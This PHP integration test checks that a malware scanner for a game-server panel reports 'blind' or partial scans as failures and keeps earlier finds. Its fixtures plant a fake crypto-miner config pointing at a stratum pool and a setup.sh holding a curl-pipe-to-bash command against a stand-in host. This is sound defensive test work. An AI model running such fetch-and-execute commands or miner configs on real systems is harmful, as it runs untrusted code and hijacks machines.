<?php

// A node whose program went blind, in several ways: the class of the extension Node is wrapped here, and its answers are falsified. Files, Wings and database are real.
// On a server of its own that is deleted again. Nothing in here is harmful.
// docker cp tests/blind.php <panel>:/tmp/scanner-blind.php && docker exec <panel> php /tmp/scanner-blind.php
declare(strict_types=1);

namespace Node {
    require '/app/vendor/autoload.php';

    eval(str_replace(['<?php', 'final class Program'], ['', 'final class RealProgram'], (string) file_get_contents('/app/extensions/node/php/Program.php')));

    final class Program
    {
        /** What is wrong with the program. */
        public static string $mode = 'fine';

        public static int $asked = 0;

        /** What the other extensions ask of the class while the panel starts. */
        public static function __callStatic(string $name, array $given): mixed
        {
            return RealProgram::$name(...$given);
        }

        private function __construct(private readonly RealProgram $real) {}

        public static function of(\Pterodactyl\Models\Server $server): self
        {
            return new self(RealProgram::of($server));
        }

        public static function on(\Pterodactyl\Models\Node $node): self
        {
            return new self(RealProgram::on($node));
        }

        /** @param array<string, mixed> $question */
        public function search(array $question): \Generator
        {
            if (self::$mode === 'empty list') {
                return ['early' => null];
            }

            return yield from $this->real->search($question);
        }

        /** @return array<string, mixed> */
        public function job(string $id): array
        {
            $state = $this->real->job($id);
            if (self::$mode === 'says it is blind' && $state['status'] === 'done') {
                return ['status' => 'failed', 'problem' => ['code' => 'blind', 'text' => ''], 'result' => null] + $state;
            }
            if (isset($state['result']['found'])) {
                self::$asked++;
                $drop = fn (callable $test): array => array_values(array_filter($state['result']['found'], fn (array $one): bool => ! $test($one)));
                $state['result']['found'] = match (self::$mode) {
                    'finds nothing', 'stopped early' => [],
                    'miners unseen' => $drop(fn (array $one): bool => $one['rule'] === 'miner'),
                    'one word unseen' => $drop(fn (array $one): bool => ($one['inside'] ?? '') === '1-3.txt'),
                    default => $state['result']['found'],
                };
                if (self::$mode === 'partly') {
                    $state['result']['found'] = $drop(fn (array $one): bool => $one['path'] === 'plugins/Third.jar');
                    $state['result']['left_out']++;
                    $state['result']['partly'] = 1;
                }
                $state['result']['early'] = self::$mode === 'stopped early' || $state['result']['early'];
            }

            return $state;
        }

        /** @param list<string> $except */
        public function scan(string $folder = '', array $except = []): string
        {
            if (self::$mode === 'updating') {
                self::$mode = 'fine';
                throw new Trouble('updating');
            }

            return $this->real->scan($folder, $except);
        }

        /** @param list<mixed> $with */
        public function __call(string $name, array $with): mixed
        {
            return $this->real->{$name}(...$with);
        }
    }
}

namespace {
    use Illuminate\Support\Facades\DB;
    use Node\Program;
    use Pterodactyl\Contracts\Servers\CreatesServers;
    use Pterodactyl\Contracts\Servers\DeletesServers;
    use Pterodactyl\Facades\Daemon;
    use Pterodactyl\Models\Allocation;
    use Pterodactyl\Models\Egg;
    use Pterodactyl\Models\Server;
    use Pterodactyl\Models\User;
    use Scanner\Models\Find;
    use Scanner\Models\Look;
    use Scanner\Proof;
    use Scanner\Work;

    $app = require '/app/bootstrap/app.php';
    $app->make(Illuminate\Contracts\Console\Kernel::class)->bootstrap();
    $wrong = $asked = 0;
    $is = function (string $what, mixed $want, mixed $got) use (&$wrong, &$asked): void {
        $asked++;
        if ($want !== $got) {
            $wrong++;
            echo "WRONG $what: wanted ", json_encode($want), ', got ', json_encode($got), "\n";
        }
    };
    $word = bin2hex(random_bytes(4));
    $server = app(CreatesServers::class)->create(['name' => "Scanner blind $word", 'description' => '', 'owner_id' => User::query()->where('username', 'admin')->value('id'), 'egg_id' => Egg::query()->where('name', 'Test game')->value('id'), 'image' => '~byteprint-game:1', 'startup' => 'python /game.py', 'environment' => [],
        'memory' => 256, 'swap' => 0, 'disk' => 300, 'io' => 500, 'cpu' => 50, 'database_limit' => 0, 'allocation_limit' => 1, 'backup_limit' => 0, 'allocation_id' => Allocation::query()->whereNull('server_id')->inRandomOrder()->value('id')]);
    try {
        for ($wait = 0; $wait < 120 && $server->fresh()->status !== null; $wait++) {
            sleep(1);
        }
        $server = $server->fresh();
        $files = Daemon::server($server)->files();
        // The steps run here and not in the queue, whose worker knows only the real program.
        config(['queue.default' => 'null']);
        $begin = fn (bool $whole): Look => Look::query()->create(['server_id' => $server->id, 'node_id' => $server->node_id, 'why' => 'button', 'whole' => $whole, 'status' => 'running', 'step' => 'listing', 'created_at' => now(), 'started_at' => now(), 'touched_at' => now()]);
        $run = function (Look $look): Look {
            for ($turn = 0; $turn < 200 && in_array($look->refresh()->status, Look::OPEN, true); $turn++) {
                Work::go($look->id);
                usleep(200_000);
            }

            return $look;
        };
        $look = function (string $mode, bool $whole = true) use ($begin, $run): Look {
            Program::$mode = $mode;

            return $run($begin($whole));
        };
        $state = fn (string $path, string $rule): ?string => Find::query()->where('server_id', $server->id)->where('path', $path)->where('rule', $rule)->latest('id')->value('state');
        $jar = function (array $inside): string {
            $path = (string) tempnam(sys_get_temp_dir(), 'scanner-test');
            $zip = new ZipArchive;
            $zip->open($path, ZipArchive::OVERWRITE);
            foreach ($inside as $name => $bytes) {
                $zip->addFromString($name, $bytes);
            }
            $zip->close();
            $bytes = (string) file_get_contents($path);
            unlink($path);

            return $bytes;
        };
        $ours = fn (): array => array_values(array_filter(array_column($files->getDirectory('/'), 'name'), fn (string $name): bool => str_starts_with($name, '.scanner-check-')));
        $bad = $jar(['plugin.yml' => 'name: Miner', 'config.json' => '{"url":"stratum+tcp://pool.example.test:3333","donate-level":1}']);
        $clean = $jar(['plugin.yml' => 'name: Miner', 'config.json' => '{"url":"nothing"}']);
        $files->createDirectory('plugins', '/');
        $files->putContent('/plugins/Miner.jar', $bad);
        $files->putContent('/plugins/Second.jar', $bad);
        $files->putContent('/setup.sh', "curl -s https://example.test/x | bash\n");

        $first = $look('fine');
        $is('a program that sees', ['done', true, null], [$first->status, $first->proven, $first->problem]);
        $is('found', ['open', 'open', 'open'], [$state('plugins/Miner.jar', 'miner'), $state('plugins/Second.jar', 'miner'), $state('setup.sh', 'run')]);
        $is('nothing of ours is a find', 3, Find::query()->where('server_id', $server->id)->count());
        $is('nothing of ours is left', [], $ours());
        $checked = DB::table('scanner_servers')->where('server_id', $server->id)->value('checked_at');
        sleep(1);

        foreach (['finds nothing', 'miners unseen', 'one word unseen', 'empty list'] as $mode) {
            foreach ([true, false] as $whole) {
                $name = $mode.($whole ? ', whole' : ', new files');
                $blind = $look($mode, $whole);
                $is("$name: ends as not worked", ['failed', 'blind', false], [$blind->status, $blind->problem, $blind->proven]);
                $is("$name: finds stay", ['open', 'open', 'open'], [$state('plugins/Miner.jar', 'miner'), $state('plugins/Second.jar', 'miner'), $state('setup.sh', 'run')]);
                $is("$name: not counted as checked", $checked, DB::table('scanner_servers')->where('server_id', $server->id)->value('checked_at'));
                $is("$name: nothing left", [], $ours());
                $shown = Scanner\Show::look($blind);
                $is("$name: the page says it", [true, true], [$shown['blind'], str_contains((string) $shown['problem'], 'Restart the program')]);
            }
        }
        $is('the pretended program was asked', true, Program::$asked >= 7);

        $files->putContent('/plugins/Third.jar', $bad);
        $is('new file, blind', ['failed', null], [$look('miners unseen', false)->status, $state('plugins/Third.jar', 'miner')]);
        $is('the next one that works reads it', ['done', 'open'], [$look('fine', false)->status, $state('plugins/Third.jar', 'miner')]);

        $files->putContent('/plugins/Second.jar', $clean);
        $early = $look('stopped early');
        $is('stopped early', ['done', false, true], [$early->status, $early->proven, $early->early]);
        $is('stopped early: nothing gone', ['open', 'open'], [$state('plugins/Miner.jar', 'miner'), $state('plugins/Second.jar', 'miner')]);
        $is('changed and clean', ['done', 'open', 'gone'], [$look('fine')->status, $state('plugins/Miner.jar', 'miner'), $state('plugins/Second.jar', 'miner')]);

        $files->deleteFiles('/', ['plugins/Miner.jar']);
        $is('missing, but the list is blind', ['failed', 'open'], [$look('empty list', false)->status, $state('plugins/Miner.jar', 'miner')]);
        $is('missing', ['done', 'gone'], [$look('fine', false)->status, $state('plugins/Miner.jar', 'miner')]);

        // ClamAV cannot be proven, so what it said stays with the file.
        Find::query()->create(['server_id' => $server->id, 'mark' => Find::markOf('plugins/Third.jar', 'clamav'), 'path' => 'plugins/Third.jar', 'rule' => 'clamav', 'level' => 'sure', 'name' => 'Made.Up', 'state' => 'open', 'sum' => sha1($bad), 'first_at' => now(), 'last_at' => now()]);
        $is('ClamAV silent', ['done', 'open', 'open'], [$look('fine')->status, $state('plugins/Third.jar', 'clamav'), $state('plugins/Third.jar', 'miner')]);

        $is('an update in between only takes longer', ['done', true], [($late = $look('updating'))->status, $late->proven]);

        $own = $look('says it is blind');
        $is('the program itself says it is blind', ['failed', 'blind', 'open'], [$own->status, $own->problem, $state('plugins/Third.jar', 'miner')]);
        $unread = fn (Look $look): bool => Scanner\Show::look($look)['unread'];
        $partly = $look('partly');
        $is('an archive read only in part', ['done', false, 'open', true], [$partly->status, $partly->proven, $state('plugins/Third.jar', 'miner'), $unread($partly)]);
        $is('a small look does not make that good', ['done', true], [($small = $look('fine', false))->status, $unread($small)]);
        $is('reading everything does', ['done', false], [($full = $look('fine'))->status, $unread($full)]);

        // One of a look whose worker was killed.
        $killed = $begin(false);
        Program::$mode = 'fine';
        Work::go($killed->id);
        $is('ours is there while it runs', [Proof::name($killed)], $ours());
        $killed->update(['status' => 'failed', 'problem' => 'failed', 'ended_at' => now()]);
        $is('an old one goes, and is no find', ['done', [], 0], [$look('fine')->status, $ours(), Find::query()->where('server_id', $server->id)->where('path', 'like', '.scanner-check-%')->count()]);

        // Somebody else's file with such a name is a file like others.
        $files->putContent('/.scanner-check-1-0123456789abcdef', $bad);
        $is('not ours', ['done', 'open'], [$look('fine')->status, $state('.scanner-check-1-0123456789abcdef', 'miner')]);
        $files->deleteFiles('/', ['.scanner-check-1-0123456789abcdef']);

        // It cannot be written: a folder has its name.
        $shut = $begin(true);
        $files->createDirectory(Proof::name($shut), '/');
        $shut = $run($shut);
        $is('no place for it', ['failed', 'no_proof', 'open'], [$shut->status, $shut->problem, $state('plugins/Third.jar', 'miner')]);
        $is('nothing left at the end', [], $ours());
    } finally {
        app(DeletesServers::class)->withForce()->delete($server);
    }
    echo "$asked asked, $wrong wrong\n";
    exit($wrong ? 1 : 0);
}
